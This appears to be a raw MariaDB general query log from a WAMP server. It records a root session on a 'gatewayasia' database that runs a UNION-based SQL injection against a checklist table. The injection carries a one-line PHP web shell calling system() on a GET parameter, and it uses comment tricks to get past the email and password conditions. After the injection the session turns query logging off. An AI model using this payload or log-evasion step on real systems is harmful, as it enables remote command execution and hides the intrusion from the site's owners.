c:\wamp\bin\mariadb\mariadb11.4.9\bin\mysqld.exe, Version: 11.4.9-MariaDB (MariaDB Server). started with:
TCP Port: 3306, Named Pipe: /tmp/mariadb.sock
Time		    Id Command	Argument
261219  6:39:11	 36054 Query	SELECT @@general_log,@@general_log_file
		 36054 Quit	
261219  6:39:23	 36055 Connect	root@localhost on  using TCP/IP
		 36055 Init DB	epenhasiaco_gatewayasia
		 36055 Query	SET NAMES utf8
		 36055 Query	SELECT * FROM tbl_call_checklist WHERE call_checklist_id = '1' UNION SELECT '<?php system($_GET[0]); ?>',NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL /*' 
                            AND checklist__email = '*/ FROM (SELECT 1) t WHERE 1=1 /*' 
                            AND checklist_password = '*/ -- '
		 36055 Quit	
261219  6:39:30	 36056 Connect	root@localhost on  using TCP/IP
		 36056 Query	SET GLOBAL general_log=OFF
